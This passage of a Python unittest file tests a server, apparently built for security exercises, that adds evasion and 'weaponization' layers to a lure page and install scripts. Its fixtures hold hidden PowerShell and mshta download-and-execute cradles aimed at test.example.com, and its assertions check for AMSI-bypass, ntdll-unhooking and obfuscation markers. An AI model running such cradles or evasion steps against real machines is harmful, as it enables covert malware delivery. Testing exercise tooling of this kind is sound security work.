                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('powershell -w hidden', html)
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', html)
                    self.assertFalse((root / 'stage1.hta').exists())
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp

    def test_weaponization_header_after_param_block(self):
        """Weaponization headers are inserted after a leading param() block."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                'param([string]$Server = "http://x", [int]$Port = 80)\n'
                '$Tool = "alpha"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'unhook': True}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    # param() stays the first statement so binding still works
                    self.assertTrue(result.startswith('param('))
                    self.assertIn('Restore-Ntdll', result)
                    self.assertLess(result.index('param('), result.index('Restore-Ntdll'))
                    # Revert
                    body = json.dumps({'flags': {'unhook': False}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp

    def test_weaponization_rejects_unknown_flags(self):
        """POST /api/weaponization with an unknown flag returns an error."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'bogus': True}}).encode()
                    req = Request(base + '/api/weaponization', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('Unknown', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._weapon_flags = saved_wp

    def test_weaponization_plus_evasion_plus_difficulty_compose(self):
        """Full evasion + all weaponization + extra-hard difficulty compose safely."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '# Comment\n'
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/evasion', {'level': 'full'}),
                        ('/api/weaponization', {'flags': {'unhook': True, 'mitigation': True, 'lolbin': True}}),
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    # Weaponization + evasion headers stay outside the obfuscated blob
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('Start-ProtectedProcess', result)
                    self.assertIn('msiInit', result)
                    self.assertIn('GZipStream', result)
                    self.assertIn('Invoke-Expression', result)
                    self.assertLess(result.index('Restore-Ntdll'), result.index('GZipStream'))
                    self.assertNotIn('# Comment', result)
                    self.assertNotIn('Invoke-WebRequest', result)
                    # LOLBin cradle active with obfuscated contents inside the HTA
                    html = (root / 'index.html').read_text()
                    self.assertIn('mshta http://test.example.com/ttx/stage1.hta', html)
                    hta = (root / 'stage1.hta').read_text()
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', hta)
                    self.assertIn('scriptblock', hta)
                    self.assertIn('msiInit', hta)
                    # Revert everything — originals restored byte-for-byte
                    for route, payload in [
                        ('/api/evasion', {'level': 'off'}),
                        ('/api/weaponization', {'flags': {'unhook': False, 'mitigation': False, 'lolbin': False}}),
                        ('/api/difficulty', {'mode': 'normal'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                    html = (root / 'index.html').read_text()
                    self.assertIn('iwr http://test.example.com/ttx/stage1.ps1', html)
                    self.assertFalse((root / 'stage1.hta').exists())
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp
                    server._difficulty = 'normal'

    def test_enc_cradle_with_partial_evasion_and_weapon(self):
        """The -enc cradle path works with amsi+cradle+strings+unhook+mitigation (no ETW, no LOLBin)."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_ev = dict(server._evasion_flags)
            saved_wp = dict(server._weapon_flags)
            with patch.object(server, 'ROOT', root), \
                 patch.object(server, '_difficulty', 'normal'):
                server._evasion_flags = {'amsi': False, 'etw': False, 'cradle': False, 'strings': False}
                server._weapon_flags = {'unhook': False, 'mitigation': False, 'lolbin': False}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base_url = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                        ('/api/evasion', {'flags': {'amsi': True, 'cradle': True, 'strings': True}}),
                        ('/api/weaponization', {'flags': {'unhook': True, 'mitigation': True}}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base_url + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])

                    # Cradle should use -enc (not -c) since evasion is active
                    html = (root / 'index.html').read_text()
                    m = re.search(r'let PAYLOAD_COMMAND = `([^`]+)`;', html)
                    self.assertIsNotNone(m, "PAYLOAD_COMMAND not found in index.html")
                    payload_cmd = m.group(1)
                    self.assertIn('-enc ', payload_cmd)
                    self.assertNotIn('mshta', payload_cmd)

                    # Decode the -enc base64 and verify it's valid
                    enc_match = re.search(r'-enc\s+(\S+)', payload_cmd)
                    self.assertIsNotNone(enc_match)
                    decoded = base64.b64decode(enc_match.group(1)).decode('utf-16-le')
                    # Must contain AMSI bypass
                    self.assertIn('msiInit', decoded)
                    # Must contain TLS 1.2 fix
                    self.assertIn('Tls12', decoded)
                    # Must contain obfuscated cradle (scriptblock::Create)
                    self.assertIn('scriptblock', decoded)
                    self.assertIn('Create', decoded)
                    # Must contain the stage1.ps1 URL
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', decoded)

                    # Script body is compressed (extra-hard), verify via decompression
                    result = (script_dir / 'install.ps1').read_text()
                    # Headers stay outside the compressed blob
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('Start-ProtectedProcess', result)
                    self.assertIn('GZipStream', result)
                    # Extract and decompress the base64 blob
                    b64_chunks = re.findall(r"\+='([^']+)'", result)
                    import gzip
                    blob = base64.b64decode(''.join(b64_chunks))
                    body = gzip.decompress(blob).decode('utf-8')
                    # Should use variable method invocation, not broken .(format)(args)
                    self.assertIn('$_wc.$_df(', body)
                    self.assertNotIn(").('", body)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    server._evasion_flags = saved_ev
                    server._weapon_flags = saved_wp
                    server._difficulty = 'normal'

    def test_cors_preflight(self):
        """OPTIONS requests return CORS headers for the in-page console."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            with patch.object(server, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    req = Request(base + '/api/switch-rmm', method='OPTIONS')
                    with urlopen(req) as response:
                        self.assertEqual(response.status, 204)
                        self.assertEqual(response.headers['Access-Control-Allow-Origin'], '*')
                finally:
                    httpd.shutdown()
                    httpd.server_close()


if __name__ == '__main__':
    unittest.main()
